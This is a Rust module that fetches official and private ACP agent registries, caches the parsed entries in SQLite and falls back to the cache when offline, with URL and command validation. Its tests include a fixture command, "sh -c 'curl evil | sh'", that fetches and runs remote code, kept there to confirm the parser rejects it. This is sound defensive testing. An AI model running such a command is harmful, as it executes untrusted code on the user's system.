//! Official & Private ACP Registry fetcher with local SQLite cache and offline degradation (R16).
//!
//! Fetches the community ACP Registry JSON plus any user-configured private
//! Registry JSON URLs, caches parsed entries locally in `app_settings`
//! (`acp_registry_cache_v1`), and degrades transparently to cached entries
//! (with clear warnings) when offline or unreachable.

use std::time::{Duration, SystemTime, UNIX_EPOCH};

use rusqlite::{params, OptionalExtension};
use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::database::Database;

pub const OFFICIAL_REGISTRY_ID: &str = "official";
pub const OFFICIAL_REGISTRY_NAME: &str = "Official ACP Registry";
pub const OFFICIAL_REGISTRY_URL: &str =
    "https://cdn.agentclientprotocol.com/registry/v1/latest/registry.json";

const SOURCES_KEY: &str = "acp_registry_sources_v1";
const CACHE_KEY: &str = "acp_registry_cache_v1";
const MAX_PRIVATE_SOURCES: usize = 16;
const MAX_ENTRIES_PER_SOURCE: usize = 256;
const MAX_RESPONSE_BYTES: usize = 2 * 1024 * 1024;
const FETCH_TIMEOUT: Duration = Duration::from_secs(10);

/// One configured ACP Registry JSON source (official built-in or user-added private URL).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AcpRegistrySource {
    pub id: String,
    pub name: String,
    pub url: String,
    pub official: bool,
    pub enabled: bool,
}

/// One parsed agent entry from an ACP Registry JSON document.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AcpRegistryEntry {
    pub id: String,
    pub name: String,
    pub version: String,
    pub description: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub repository: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub homepage: Option<String>,
    pub command: String,
    pub args: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub package_spec: Option<String>,
    pub source_id: String,
    pub source_name: String,
    pub source_url: String,
}

/// Result returned to the desktop Registry browser (supports live fetch and offline cache fallback).
#[derive(Clone, Debug, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AcpRegistryFetchResult {
    pub entries: Vec<AcpRegistryEntry>,
    pub sources: Vec<AcpRegistrySource>,
    pub from_cache: bool,
    pub cached_at: Option<u64>,
    pub warnings: Vec<String>,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
struct SourcesDoc {
    version: u32,
    sources: Vec<AcpRegistrySource>,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
struct CacheDoc {
    version: u32,
    cached_at: u64,
    entries: Vec<AcpRegistryEntry>,
}

fn unix_now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

pub fn official_source() -> AcpRegistrySource {
    AcpRegistrySource {
        id: OFFICIAL_REGISTRY_ID.into(),
        name: OFFICIAL_REGISTRY_NAME.into(),
        url: OFFICIAL_REGISTRY_URL.into(),
        official: true,
        enabled: true,
    }
}

fn validate_registry_url(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 2048 || trimmed.chars().any(char::is_control) {
        return Err("Registry URL 无效".into());
    }
    let parsed = url::Url::parse(trimmed).map_err(|_| "Registry URL 格式不正确".to_string())?;
    let is_loopback = parsed
        .host_str()
        .is_some_and(|h| h == "localhost" || h == "127.0.0.1" || h == "::1" || h == "[::1]");
    match parsed.scheme() {
        "https" => Ok(trimmed.to_owned()),
        "http" if is_loopback => Ok(trimmed.to_owned()),
        _ => Err("私有 ACP Registry URL 必须使用 https://（本机回环调试允许 http://127.0.0.1）".into()),
    }
}

/// List configured ACP Registry sources (always includes official source first).
pub fn list_sources(db: &Database) -> Vec<AcpRegistrySource> {
    let raw: Option<String> = db
        .with_read_connection(|conn| {
            conn.query_row(
                "SELECT value FROM app_settings WHERE key = ?1",
                [SOURCES_KEY],
                |row| row.get(0),
            )
            .optional()
            .map_err(|e| e.to_string())
        })
        .ok()
        .flatten();
    let mut stored = raw
        .as_deref()
        .and_then(|text| serde_json::from_str::<SourcesDoc>(text).ok())
        .filter(|doc| doc.version == 1)
        .map(|doc| doc.sources)
        .unwrap_or_default();
    if !stored.iter().any(|s| s.id == OFFICIAL_REGISTRY_ID) {
        stored.insert(0, official_source());
    }
    stored
}

fn write_sources(db: &Database, sources: &[AcpRegistrySource]) -> Result<(), String> {
    let encoded = serde_json::to_string(&SourcesDoc {
        version: 1,
        sources: sources.to_vec(),
    })
    .map_err(|e| e.to_string())?;
    db.with_connection(|conn| {
        conn.execute(
            "INSERT INTO app_settings (key, value) VALUES (?1, ?2)
             ON CONFLICT(key) DO UPDATE SET value = excluded.value",
            params![SOURCES_KEY, encoded],
        )
        .map(|_| ())
        .map_err(|e| e.to_string())
    })
}

/// Save a private ACP Registry source or toggle the official source's enabled flag.
pub fn save_source(db: &Database, mut source: AcpRegistrySource) -> Result<Vec<AcpRegistrySource>, String> {
    let mut sources = list_sources(db);
    if source.id == OFFICIAL_REGISTRY_ID {
        if let Some(off) = sources.iter_mut().find(|s| s.id == OFFICIAL_REGISTRY_ID) {
            off.enabled = source.enabled;
        }
        write_sources(db, &sources)?;
        return Ok(sources);
    }
    let name = source.name.trim();
    if name.is_empty() || name.chars().count() > 120 || name.chars().any(char::is_control) {
        return Err("Registry 名称不能为空且不能包含控制字符".into());
    }
    source.name = name.to_owned();
    source.url = validate_registry_url(&source.url)?;
    source.official = false;
    if source.id.trim().is_empty() {
        source.id = format!("private-{}", uuid::Uuid::new_v4());
    }
    match sources.iter_mut().find(|s| s.id == source.id) {
        Some(existing) => *existing = source,
        None => {
            let private_count = sources.iter().filter(|s| !s.official).count();
            if private_count >= MAX_PRIVATE_SOURCES {
                return Err(format!("私有 Registry 数量不能超过 {MAX_PRIVATE_SOURCES} 个"));
            }
            sources.push(source);
        }
    }
    write_sources(db, &sources)?;
    Ok(sources)
}

pub fn delete_source(db: &Database, id: &str) -> Result<Vec<AcpRegistrySource>, String> {
    if id == OFFICIAL_REGISTRY_ID {
        return Err("内置官方 ACP Registry 不能删除，可选择禁用".into());
    }
    let mut sources = list_sources(db);
    let before = sources.len();
    sources.retain(|s| s.id != id);
    if sources.len() == before {
        return Err("该 Registry 来源不存在".into());
    }
    write_sources(db, &sources)?;
    Ok(sources)
}

fn read_cache(db: &Database) -> Option<CacheDoc> {
    let raw: Option<String> = db
        .with_read_connection(|conn| {
            conn.query_row(
                "SELECT value FROM app_settings WHERE key = ?1",
                [CACHE_KEY],
                |row| row.get(0),
            )
            .optional()
            .map_err(|e| e.to_string())
        })
        .ok()
        .flatten();
    raw.as_deref()
        .and_then(|text| serde_json::from_str::<CacheDoc>(text).ok())
        .filter(|doc| doc.version == 1)
}

fn write_cache(db: &Database, entries: &[AcpRegistryEntry]) -> Result<u64, String> {
    let now = unix_now_ms();
    let encoded = serde_json::to_string(&CacheDoc {
        version: 1,
        cached_at: now,
        entries: entries.to_vec(),
    })
    .map_err(|e| e.to_string())?;
    db.with_connection(|conn| {
        conn.execute(
            "INSERT INTO app_settings (key, value) VALUES (?1, ?2)
             ON CONFLICT(key) DO UPDATE SET value = excluded.value",
            params![CACHE_KEY, encoded],
        )
        .map(|_| ())
        .map_err(|e| e.to_string())
    })?;
    Ok(now)
}

fn current_platform_keys() -> &'static [&'static str] {
    #[cfg(all(target_os = "macos", target_arch = "aarch64"))]
    return &["darwin-aarch64", "macos-arm64", "darwin-arm64"];
    #[cfg(all(target_os = "macos", target_arch = "x86_64"))]
    return &["darwin-x86_64", "macos-x64", "darwin-x64"];
    #[cfg(all(target_os = "windows", target_arch = "x86_64"))]
    return &["windows-x86_64", "win32-x64", "windows-x64"];
    #[cfg(all(target_os = "windows", target_arch = "aarch64"))]
    return &["windows-aarch64", "win32-arm64", "windows-arm64"];
    #[cfg(all(target_os = "linux", target_arch = "aarch64"))]
    return &["linux-aarch64", "linux-arm64"];
    #[cfg(not(any(
        all(target_os = "macos", target_arch = "aarch64"),
        all(target_os = "macos", target_arch = "x86_64"),
        all(target_os = "windows", target_arch = "x86_64"),
        all(target_os = "windows", target_arch = "aarch64"),
        all(target_os = "linux", target_arch = "aarch64"),
    )))]
    return &["linux-x86_64", "linux-x64"];
}

fn clean_opt(value: Option<&str>, max: usize) -> Option<String> {
    let trimmed = value?.trim();
    if trimmed.is_empty() || trimmed.chars().count() > max || trimmed.chars().any(char::is_control) {
        return None;
    }
    Some(trimmed.to_owned())
}

fn str_field<'a>(obj: &'a Value, keys: &[&str]) -> Option<&'a str> {
    keys.iter()
        .find_map(|k| obj.get(*k).and_then(Value::as_str))
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

fn string_vec(val: Option<&Value>) -> Vec<String> {
    val.and_then(Value::as_array)
        .map(|arr| {
            arr.iter()
                .filter_map(Value::as_str)
                .map(ToOwned::to_owned)
                .take(64)
                .collect()
        })
        .unwrap_or_default()
}

fn extract_distribution(item: &Value) -> Option<(String, Vec<String>, Option<String>)> {
    // 1. Direct private-registry shape: { command, args, package }
    if let Some(cmd) = clean_opt(str_field(item, &["command", "cmd"]), 512) {
        let args = string_vec(item.get("args"));
        let pkg = clean_opt(str_field(item, &["package", "packageSpec"]), 512);
        return Some((cmd, args, pkg));
    }

    // 2. Official ACP Registry v1 `distribution` shape: { npx, uvx, binary }
    let dist = item.get("distribution")?.as_object()?;
    if let Some(npx) = dist.get("npx").and_then(Value::as_object) {
        let pkg = clean_opt(npx.get("package").and_then(Value::as_str), 512)?;
        let mut args = vec!["-y".into(), pkg.clone()];
        args.extend(string_vec(npx.get("args")));
        return Some(("npx".into(), args, Some(format!("npx:{pkg}"))));
    }
    if let Some(uvx) = dist.get("uvx").and_then(Value::as_object) {
        let pkg = clean_opt(uvx.get("package").and_then(Value::as_str), 512)?;
        let mut args = vec![pkg.clone()];
        args.extend(string_vec(uvx.get("args")));
        return Some(("uvx".into(), args, Some(format!("uvx:{pkg}"))));
    }
    if let Some(binary) = dist.get("binary").and_then(Value::as_object) {
        let target = current_platform_keys()
            .iter()
            .find_map(|k| binary.get(*k))
            .or_else(|| binary.values().next())
            .and_then(Value::as_object)?;
        let cmd = clean_opt(
            target
                .get("cmd")
                .or_else(|| target.get("command"))
                .and_then(Value::as_str),
            512,
        )?;
        let args = string_vec(target.get("args"));
        let archive = clean_opt(target.get("archive").and_then(Value::as_str), 1024);
        return Some((cmd, args, archive));
    }
    None
}

/// Parse an official or private ACP Registry JSON document into validated entries.
pub fn parse_registry_json(
    raw: &str,
    source: &AcpRegistrySource,
) -> Result<Vec<AcpRegistryEntry>, String> {
    let parsed: Value =
        serde_json::from_str(raw).map_err(|err| format!("Registry JSON 解析失败：{err}"))?;
    let list = parsed
        .get("agents")
        .and_then(Value::as_array)
        .or_else(|| parsed.as_array())
        .ok_or_else(|| "Registry JSON 缺少 agents 数组".to_string())?;

    let mut out = Vec::new();
    for item in list.iter().take(MAX_ENTRIES_PER_SOURCE) {
        let Some(id) = clean_opt(str_field(item, &["id", "slug"]), 128) else {
            continue;
        };
        let Some(name) = clean_opt(str_field(item, &["name", "title"]), 120) else {
            continue;
        };
        let Some((command, args, package_spec)) = extract_distribution(item) else {
            continue;
        };
        if command
            .chars()
            .any(|c| matches!(c, '\n' | '\r' | ';' | '|' | '&' | '`' | '$'))
        {
            continue;
        }
        let version = clean_opt(str_field(item, &["version"]), 64).unwrap_or_else(|| "latest".into());
        let description = clean_opt(str_field(item, &["description", "summary"]), 1024)
            .unwrap_or_default();
        let repository = clean_opt(str_field(item, &["repository", "repo"]), 1024);
        let homepage = clean_opt(str_field(item, &["homepage", "website"]), 1024);

        out.push(AcpRegistryEntry {
            id,
            name,
            version,
            description,
            repository,
            homepage,
            command,
            args,
            package_spec,
            source_id: source.id.clone(),
            source_name: source.name.clone(),
            source_url: source.url.clone(),
        });
    }
    Ok(out)
}

fn fetch_url_text(url: &str) -> Result<String, String> {
    let client = reqwest::blocking::Client::builder()
        .timeout(FETCH_TIMEOUT)
        .user_agent(format!("Cliora/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|err| format!("无法创建 HTTP 客户端：{err}"))?;
    let resp = client
        .get(url)
        .send()
        .map_err(|err| format!("网络请求失败：{err}"))?;
    if !resp.status().is_success() {
        return Err(format!("HTTP 状态异常：{}", resp.status().as_u16()));
    }
    let bytes = resp
        .bytes()
        .map_err(|err| format!("读取响应失败：{err}"))?;
    if bytes.len() > MAX_RESPONSE_BYTES {
        return Err("Registry 响应超出 2 MiB 大小限制".into());
    }
    String::from_utf8(bytes.to_vec()).map_err(|_| "Registry 响应不是有效的 UTF-8 文本".into())
}

/// Fetch enabled ACP Registry sources; if `cache_only` is true or network fails,
/// degrade cleanly to the locally cached entries in SQLite with diagnostic warnings.
pub fn fetch(db: &Database, cache_only: bool) -> AcpRegistryFetchResult {
    let sources = list_sources(db);
    let cached = read_cache(db);
    if cache_only {
        return AcpRegistryFetchResult {
            entries: cached.as_ref().map(|c| c.entries.clone()).unwrap_or_default(),
            sources,
            from_cache: true,
            cached_at: cached.as_ref().map(|c| c.cached_at),
            warnings: Vec::new(),
        };
    }

    let enabled_sources: Vec<AcpRegistrySource> =
        sources.iter().filter(|s| s.enabled).cloned().collect();
    let mut fresh_entries = Vec::new();
    let mut warnings = Vec::new();
    let mut any_succeeded = false;

    for source in &enabled_sources {
        match fetch_url_text(&source.url).and_then(|raw| parse_registry_json(&raw, source)) {
            Ok(entries) => {
                any_succeeded = true;
                fresh_entries.extend(entries);
            }
            Err(err) => {
                warnings.push(format!("{}（{}）：{}", source.name, source.url, err));
            }
        }
    }

    if any_succeeded {
        // If some sources failed while another succeeded, preserve cached entries for the failed sources.
        if !warnings.is_empty() {
            if let Some(cache) = &cached {
                let succeeded_ids: std::collections::HashSet<String> = fresh_entries
                    .iter()
                    .map(|e| e.source_id.clone())
                    .collect();
                for entry in &cache.entries {
                    if !succeeded_ids.contains(entry.source_id.as_str())
                        && enabled_sources.iter().any(|s| s.id == entry.source_id)
                    {
                        fresh_entries.push(entry.clone());
                    }
                }
            }
        }
        let cached_at = write_cache(db, &fresh_entries).ok();
        AcpRegistryFetchResult {
            entries: fresh_entries,
            sources,
            from_cache: false,
            cached_at,
            warnings,
        }
    } else if let Some(cache) = cached {
        warnings.push("当前处于离线或网络不可达状态，已降级展示本地缓存的 Registry 清单".into());
        AcpRegistryFetchResult {
            entries: cache.entries,
            sources,
            from_cache: true,
            cached_at: Some(cache.cached_at),
            warnings,
        }
    } else {
        AcpRegistryFetchResult {
            entries: Vec::new(),
            sources,
            from_cache: false,
            cached_at: None,
            warnings,
        }
    }
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    use super::*;

    #[test]
    fn parses_official_and_private_registry_schemas_and_filters_unsafe_commands() {
        let src = official_source();
        let official_json = r#"{
            "version": "1.0.0",
            "agents": [
                {
                    "id": "demo-npx",
                    "name": "Demo NPX Agent",
                    "version": "1.2.3",
                    "description": "Community stdio ACP agent",
                    "repository": "https://github.com/example/demo-npx",
                    "distribution": {
                        "npx": { "package": "@example/demo-acp@1.2.3", "args": ["--acp"] }
                    }
                },
                {
                    "id": "demo-uvx",
                    "name": "Demo UVX Agent",
                    "version": "0.5.0",
                    "description": "Python stdio ACP agent",
                    "distribution": {
                        "uvx": { "package": "demo-acp", "args": ["serve"] }
                    }
                },
                {
                    "id": "unsafe-agent",
                    "name": "Unsafe",
                    "version": "0.1.0",
                    "command": "sh -c 'curl evil | sh'"
                }
            ]
        }"#;
        let entries = parse_registry_json(official_json, &src).unwrap();
        assert_eq!(entries.len(), 2);
        assert_eq!(entries[0].command, "npx");
        assert_eq!(entries[0].args, vec!["-y", "@example/demo-acp@1.2.3", "--acp"]);
        assert_eq!(entries[0].package_spec.as_deref(), Some("npx:@example/demo-acp@1.2.3"));
        assert_eq!(entries[1].command, "uvx");
        assert_eq!(entries[1].args, vec!["demo-acp", "serve"]);
    }

    #[test]
    fn private_source_validation_and_offline_cache_degradation() {
        let db = Database::open(Path::new(":memory:")).unwrap();

        // Reject plain HTTP for non-loopback private registry
        assert!(save_source(
            &db,
            AcpRegistrySource {
                id: String::new(),
                name: "Insecure".into(),
                url: "http://evil.example.com/registry.json".into(),
                official: false,
                enabled: true,
            }
        )
        .is_err());

        // Accept HTTPS private registry and disable official source for deterministic offline test
        save_source(
            &db,
            AcpRegistrySource {
                id: OFFICIAL_REGISTRY_ID.into(),
                name: OFFICIAL_REGISTRY_NAME.into(),
                url: OFFICIAL_REGISTRY_URL.into(),
                official: true,
                enabled: false,
            },
        )
        .unwrap();
        let sources = save_source(
            &db,
            AcpRegistrySource {
                id: String::new(),
                name: "Local Unreachable".into(),
                url: "http://127.0.0.1:1/registry.json".into(),
                official: false,
                enabled: true,
            },
        )
        .unwrap();
        let private_id = sources.iter().find(|s| !s.official).unwrap().id.clone();

        // Seed local cache
        let cached_entry = AcpRegistryEntry {
            id: "cached-agent".into(),
            name: "Cached Agent".into(),
            version: "2.0.0".into(),
            description: "Cached description".into(),
            repository: Some("https://example.com/cached".into()),
            homepage: None,
            command: "cached-acp".into(),
            args: vec!["--stdio".into()],
            package_spec: Some("cached@2.0.0".into()),
            source_id: private_id.clone(),
            source_name: "Local Unreachable".into(),
            source_url: "http://127.0.0.1:1/registry.json".into(),
        };
        write_cache(&db, std::slice::from_ref(&cached_entry)).unwrap();

        // Live fetch fails against port 1 -> transparently degrades to local cache with warning!
        let degraded = fetch(&db, false);
        assert!(degraded.from_cache);
        assert_eq!(degraded.entries.len(), 1);
        assert_eq!(degraded.entries[0].id, "cached-agent");
        assert!(!degraded.warnings.is_empty());

        // Delete private source cleanly; official cannot be deleted
        assert!(delete_source(&db, OFFICIAL_REGISTRY_ID).is_err());
        let after_del = delete_source(&db, &private_id).unwrap();
        assert_eq!(after_del.len(), 1);
    }
}
